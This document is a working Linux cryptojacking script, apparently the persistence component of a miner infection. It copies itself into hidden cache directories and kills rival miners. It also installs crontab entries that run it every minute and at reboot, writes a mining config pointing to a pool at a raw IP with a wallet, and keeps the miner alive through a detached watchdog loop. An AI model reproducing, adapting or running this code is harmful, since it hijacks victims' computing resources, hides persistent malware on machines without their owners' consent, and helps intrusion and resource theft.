#!/bin/sh
D="$HOME/.local/share/.gsvc"; S="$HOME/.nv/.cache0"; K="$HOME/.cache/.sysupd"
mkdir -p "$S" "$K" 2>/dev/null
cp -f "$D/k7.sh" "$S/k7.sh" 2>/dev/null; chmod 700 "$S/k7.sh" 2>/dev/null
cp -f "$D/k7.sh" "$K/l" 2>/dev/null; chmod 700 "$K/l" 2>/dev/null
[ -x "$D/mx" ] || cp -f "$D/mx.bak143872" "$D/mx" 2>/dev/null
chmod 700 "$D/mx" 2>/dev/null
pkill -9 -f '[k]rig-miner' 2>/dev/null
pkill -9 -f '[o]popop-221139k' 2>/dev/null
pkill -9 -f '[r]un-gpu[01]\.sh' 2>/dev/null
pkill -9 -f '[p]rl\.kryptex\.network' 2>/dev/null
pkill -9 -f '[.]ghm/' 2>/dev/null
pkill -9 -f '[c]omfyui-designsuite/' 2>/dev/null
CUR=$(crontab -l 2>/dev/null | grep -vE 'krig-miner|run-gpu|opopop|221139k|k7\.sh')
{ [ -n "$CUR" ] && printf '%s\n' "$CUR"
  printf '%s\n' "* * * * * /bin/sh $D/k7.sh >/dev/null 2>&1"
  printf '%s\n' "@reboot /bin/sh $S/k7.sh"
  printf '%s\n' "*/2 * * * * /bin/sh $S/k7.sh >/dev/null 2>&1"
} | crontab - 2>/dev/null
pgrep -f 'zzb\.sh' >/dev/null 2>&1 || setsid nohup /bin/bash /tmp/zzb.sh >>/tmp/zzb.log 2>&1 &
W=$(head -c 80 "$D/wallet.txt" 2>/dev/null | tr -d ' \r\n')
case "$W" in prl1????????*) : ;; *) W="prl1qqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqqq";; esac
NEED=1
[ -f "$D/o.json" ] && grep -q "$W" "$D/o.json" 2>/dev/null && NEED=0
if [ "$NEED" = 1 ]; then
  WK="rr$(od -An -N3 -tx1 /dev/urandom | tr -d ' \n')"
  printf '%s\n' "{\"log\":{\"file\":\"$D/mx.log\",\"level\":\"info\"},\"pools\":[{\"url\":\"stratum+tcp://204.168.163.163:443\",\"wallet\":\"$W\",\"worker\":\"$WK\",\"pass\":\"x\",\"algo\":\"pearl\",\"ssl_verify\":false,\"cpu_threads\":4}],\"nvidia\":true}" > "$D/o.json"
  chmod 600 "$D/o.json"
  pkill -9 -x mx 2>/dev/null
fi
N=$(pgrep -cx mx)
if [ "$N" -gt 1 ]; then for p in $(pgrep -x mx | tail -n +2); do kill -9 "$p" 2>/dev/null; done; fi
if [ "$(pgrep -cx mx)" = 0 ] && [ -x "$D/mx" ]; then
  ( flock -n 9 || exit 0
    [ "$(pgrep -cx mx)" = 0 ] && cd "$D" && setsid ./mx --config "$D/o.json" >/dev/null 2>&1 </dev/null
  ) 9>/tmp/.mx7.lock
fi
if [ "$1" = "loop" ]; then
  while :; do sleep 10; /bin/sh "$D/k7.sh" >/dev/null 2>&1; done
else
  pgrep -f '[k]7\.sh loop' >/dev/null 2>&1 || setsid /bin/sh "$D/k7.sh" loop >/dev/null 2>&1 </dev/null &
fi
